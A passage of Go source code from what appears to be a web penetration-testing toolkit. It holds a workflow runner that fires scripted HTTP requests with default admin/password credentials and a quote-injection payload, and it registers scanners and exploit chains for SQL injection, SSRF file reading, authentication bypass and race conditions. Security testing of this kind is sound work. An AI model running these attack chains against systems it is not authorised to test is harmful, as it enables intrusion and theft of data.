		if jerr := json.Unmarshal(data, &wrapper); jerr != nil || len(wrapper.Steps) == 0 {
			return wfDef{}, invalidArgs("工作流 JSON 无效")
		}
		def = wfDef{Name: wrapper.Name, Steps: wrapper.Steps}
	}
	if len(def.Steps) == 0 {
		return wfDef{}, invalidArgs("工作流没有步骤")
	}
	if len(def.Steps) > 100 {
		def.Steps = def.Steps[:100]
	}
	if def.Name == "" {
		def.Name = name
	}
	return def, nil
}

func workflowRun(ctx context.Context, args callArgs) (any, error) {
	wfName, err := args.reqStr("workflow")
	if err != nil {
		return nil, err
	}
	targetArg, err := args.reqStr("target")
	if err != nil {
		return nil, err
	}
	base, err := targetBaseURL(targetArg)
	if err != nil {
		return nil, err
	}
	def, err := loadWorkflowDef(wfName)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	vars := map[string]string{
		"target":   base,
		"username": args.str("username", "admin"),
		"password": args.str("password", "password"),
		"code":     args.str("code", "123456"),
		"email":    args.str("email", "test@example.com"),
		"payload":  args.str("payload", "'"),
		"token":    args.str("token", ""),
	}
	results := []map[string]any{}
	for _, step := range def.Steps {
		stepName := step.Name
		if stepName == "" {
			stepName = step.Action
		}
		if ok, cerr := evalWfCondition(step.Condition, vars); cerr != nil || !ok {
			results = append(results, map[string]any{
				"step": stepName, "action": step.Action, "status": "skipped",
				"condition_met": ok, "error": compileError(cerr),
			})
			continue
		}
		params := map[string]any{}
		for k, v := range step.Params {
			params[k] = interpolateValue(v, vars)
		}
		rawURL := strings.TrimSpace(fmt.Sprint(params["url"]))
		if _, verr := validateHTTPURL(rawURL); verr != nil {
			results = append(results, map[string]any{
				"step": stepName, "action": step.Action, "status": "error",
				"error": "URL 无效: " + rawURL,
			})
			continue
		}
		headers := map[string]string{}
		if hm, ok := params["headers"].(map[string]any); ok {
			for k, v := range hm {
				if validHeaderName(k) && !isHopHeader(k) {
					headers[k] = sanitizeHeaderValue(fmt.Sprint(v))
				}
			}
		}
		attempts := 1
		if step.Retry > 0 {
			attempts += clampInt(step.Retry, 0, 2)
		}
		var r *httpResult
		for attempt := 0; attempt < attempts; attempt++ {
			switch strings.ToLower(step.Action) {
			case "http_get", "extract_session":
				r = s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, Headers: headers})
			case "http_post":
				dataMap := map[string]string{}
				if dm, ok := params["data"].(map[string]any); ok {
					for k, v := range dm {
						dataMap[k] = fmt.Sprint(v)
					}
				}
				if body, ok := params["json"].(map[string]any); ok {
					r = s.request(ctx, rawURL, reqOpts{Method: http.MethodPost, JSON: body, Headers: headers})
				} else if rawBody, ok := params["body"].(string); ok && rawBody != "" && len(dataMap) == 0 {
					r = s.request(ctx, rawURL, reqOpts{Method: http.MethodPost, RawBody: []byte(rawBody), Headers: headers})
				} else {
					method := strings.ToUpper(strings.TrimSpace(fmt.Sprint(params["method"])))
					if method == "" || method == "<NIL>" {
						method = http.MethodPost
					}
					switch method {
					case http.MethodPut, http.MethodPatch, http.MethodDelete:
						r = s.request(ctx, rawURL, reqOpts{Method: method, Form: dataMap, Headers: headers})
					default:
						r = s.request(ctx, rawURL, reqOpts{Method: http.MethodPost, Form: dataMap, Headers: headers})
					}
				}
			default:
				results = append(results, map[string]any{
					"step": stepName, "action": step.Action, "status": "error",
					"error": "未知动作: " + step.Action,
				})
				r = nil
			}
			if r == nil || (respOK(r) && r.Status != 0) || attempt == attempts-1 {
				break
			}
			if step.RetryDelay > 0 {
				delay := clampFloat(step.RetryDelay, 0, 5)
				time.Sleep(time.Duration(delay * float64(time.Second)))
			}
		}
		entry := map[string]any{"step": stepName, "action": step.Action, "url": rawURL, "status": 0, "length": 0}
		if r != nil {
			if respOK(r) {
				entry["status"] = r.Status
				entry["length"] = len(r.Body)
				entry["final_url"] = r.FinalURL
				vars["attempt_"+stepName] = strconv.Itoa(r.Status)
				vars[stepName] = strconv.Itoa(r.Status)
				if step.Action == "extract_session" || strings.Contains(strings.ToLower(stepName), "token") || strings.Contains(strings.ToLower(stepName), "extract") {
					if token := extractTokenFromBody(r.Text); token != "" {
						vars["token"] = token
						entry["token_extracted"] = true
					}
					if strings.Contains(step.Action, "extract") {
						entry["body_preview"] = respPreview(r, 200)
					}
				}
			} else {
				entry["error"] = respPreview(r, 160)
			}
		}
		results = append(results, entry)
	}
	res := map[string]any{
		"tool":     "workflow",
		"workflow": def.Name,
		"target":   base,
		"results":  results,
	}
	return res, nil
}

// --- tool registration ------------------------------------------------------

func logicTools() []toolDef {
	return append([]toolDef{
		netTool("bizlogic", "业务逻辑漏洞检测（MFA/价格篡改/批量赋值/OAuth/优惠券/流程绕过/IDOR/限流）", injectArgs("id"), bizLogicRun),
		netTool("bizlogic-v2", "业务逻辑 v2（约束图 + 条件竞争组合检测）", injectArgs("q"), bizLogicV2Run),
		netTool("race", "条件竞争检测（并发请求状态/长度/响应差分）", injectArgs("q",
			intArg("concurrency", "并发数（默认 20）", false, 2, 100),
			intArg("rounds", "轮次（默认 3）", false, 1, 10),
		), raceRun),
		netTool("race-profile", "条件竞争窗口探测（多并发级别画像）", injectArgs("q",
			intArg("rounds", "每个并发级别轮次（默认 1）", false, 1, 5),
		), raceProfileRun),
		netTool("workflow-trace", "工作流/重定向轨迹追踪", urlOnlyArgs(), workflowTraceRun),
		netTool("deviation", "偏差先知检测（方法篡改/IDOR/批量赋值/约束破坏/状态回放）", injectArgs("q"), deviationRun),
		netTool("constraint", "参数约束图分析（价格/数量/百分比/批量赋值约束与变异）", injectArgs("q"), constraintRun),
		netTool("verify", "二次验证（按漏洞类型调用对应检测器确认）", urlOnlyArgs(
			paramArg("id"),
			enumArg("vuln_type", "漏洞类型", true, "sqli", "ssrf", "xss", "ssti", "cmdi", "lfi", "nosqli", "xxe"),
		), verifyRun),
		netTool("chain-sqli-lfi", "交叉验证：SQLi 注入 + LOAD_FILE 文件读取", injectArgs("q"), chainSqliLfiRun),
		netTool("chain-sqli-auth", "交叉验证：SQLi 注入 + 认证绕过", injectArgs("username"), chainSqliAuthRun),
		netTool("chain-ssrf-lfi", "交叉验证：SSRF + file:// 本地文件读取", injectArgs("url"), chainSsrfLfiRun),
		netTool("chain", "利用链组合（支持 full_chain/pwn_all 及 13 条定向利用链）", injectArgs("id",
			optStr("chain", "利用链名称（默认 full_chain）"),
		), chainRun),
		netTool("workflow", "工作流执行（内置 6 个流程或 JSON 文件，受文件根目录限制）", []argSpec{
			strArg("workflow", "内置工作流名称或 JSON 文件路径（受 AIMY_TOOLS_FILE_ROOT 限制）", true),
			strArg("target", "目标基础 URL", true),
			optStr("username", "用户名变量（默认 admin）"),
			optStr("password", "密码变量（默认 password）"),
			optStr("code", "OTP 变量（默认 123456）"),
			optStr("email", "邮箱变量（默认 test@example.com）"),
			optStr("payload", "payload 变量（默认 '）"),
			optStr("token", "token 变量"),
		}, workflowRun),
	}, pointTools()...)
}

func bizLogicV2Run(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "q")
	post := args.boolv("post")
	data := postDataMap(args)
	res := newResult("bizlogic-v2", rawURL)
	res["url"] = rawURL
	res["parameter"] = param

	cRes := newResult("constraint", rawURL)
	cSummary, cSpecs := analyzeConstraints(ctx, s, rawURL, param, post, data, cRes)
	addSpecs(res, cSpecs)
	cRes["vulnerable"] = len(resultFindingsList(cRes)) > 0
	if len(resultFindingsList(cRes)) > 0 {
		cRes["confidence_score"] = 0.6
	}
	cOut := map[string]any{
		"vulnerable": len(resultFindingsList(cRes)) > 0,
		"graph":      cSummary,
		"findings":   resultFindingsList(cRes),
	}

	rOut := raceTestEndpoint(ctx, s, rawURL, param, raceMethodFor(rawURL, post, data), data, 15, 2)
	rFindings := []map[string]any{}
	if v, _ := rOut["vulnerable"].(bool); v {
		f := map[string]any{
			"type": "race_condition", "severity": "medium",
			"title": "条件竞争（并发响应差异）",
			"url":   rawURL, "parameter": param,
			"evidence":   firstNonEmpty(rOut["evidence"].([]string)...),
			"confidence": "medium", "confidence_score": 0.55,
		}
		rFindings = append(rFindings, f)
		addFinding(res, findingSpec{
			Type: "race_condition", Severity: "medium", Title: "条件竞争（并发响应差异）",
			URL: rawURL, Param: param, Evidence: firstNonEmpty(rOut["evidence"].([]string)...),
			ConfidenceScore: 0.55,
		})
	}
	rOut["findings"] = rFindings

	res["vulnerable"] = len(resultFindingsList(res)) > 0
	res["checks"] = map[string]any{"constraints": cOut, "race": rOut}
	return finishResult(res), nil
}

// pointTools is implemented in points.go.
func pointTools() []toolDef { return pointScanTools() }

// keep imports used even if build tags change
var _ = http.MethodGet
